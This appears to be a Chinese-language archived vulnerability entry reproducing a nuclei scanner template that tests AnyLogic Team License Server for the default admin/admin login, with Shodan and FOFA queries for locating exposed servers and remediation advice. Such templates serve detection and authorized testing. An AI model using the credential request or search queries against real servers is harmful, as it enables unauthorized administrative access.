---
title: 'anylogic-server-default-login: AnyLogic Team License Server - Default Login'
cve: ''
severity: 高危
type: ''
vendor: anylogic
product: team_license_server
published: '2026-11-29'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/anylogic/anylogic-server-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mMs5U0EHrEhrIVhF-anwnIZOb1v2yy72lJkodau9Zyz1CVtJjU4UClL7OhtsmnsozYrXAl1uHNM_sstDBpdFUT6YmrqNKhUmUvmLQBdt_attJyY4ZQ
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/anylogic/anylogic-server-default-login.yaml
---

# anylogic-server-default-login: AnyLogic Team License Server - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mMs5U0EHrEhrIVhF-anwnIZOb1v2yy72lJkodau9Zyz1CVtJjU4UClL7OhtsmnsozYrXAl1uHNM_sstDBpdFUT6YmrqNKhUmUvmLQBdt_attJyY4ZQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：team_license_server
- **收录日期**：2026-11-29
- **PoC 状态**：Public

## 描述

AnyLogic Team License Server accepts the default admin/admin credentials when its administrator account has not been secured.

## PoC

```yaml
id: anylogic-server-default-login

info:
  name: AnyLogic Team License Server - Default Login
  author: mr-pmillz
  severity: high
  description: |
    AnyLogic Team License Server accepts the default admin/admin credentials when its administrator account has not been secured.
  impact: |
    An attacker can access license usage information and administrative license server settings.
  remediation: |
    Change the administrator credentials in the server's conf/serv.properties file, keep needLogin=True, and restrict network access to the server console.
  reference:
    - https://www.anylogic.com/upload/activation-guides/activation_of_anylogic_university_server_license.pdf
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-request: 1
    shodan-query: 'http.html:"AnyLogic Team License Server"'
    fofa-query: 'body="AnyLogic Team License Server"'
    vendor: anylogic
    product: team_license_server
  tags: default-login,anylogic,license-server

variables:
  username: admin
  password: admin

http:
  - raw:
      - |
        POST /login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        un={{url_encode(username)}}&pw={{url_encode(password)}}&login=Sign+in

    host-redirects: true
    max-redirects: 1
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "AnyLogic Team License Server"
          - "Sign out"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f3180d720a097c42d5db281fed8c88ee2a942bb181a92e880352109b4a63fbb002204a26f72d3f410f623db49d6e92e985db855fb4cd902a8d9de340de02ea2d575f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_anylogic-server-default-login-anylogic-team-license-server-default-login.yaml`](../../pocs/2026/2026_anylogic-server-default-login-anylogic-team-license-server-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/anylogic/anylogic-server-default-login.yaml
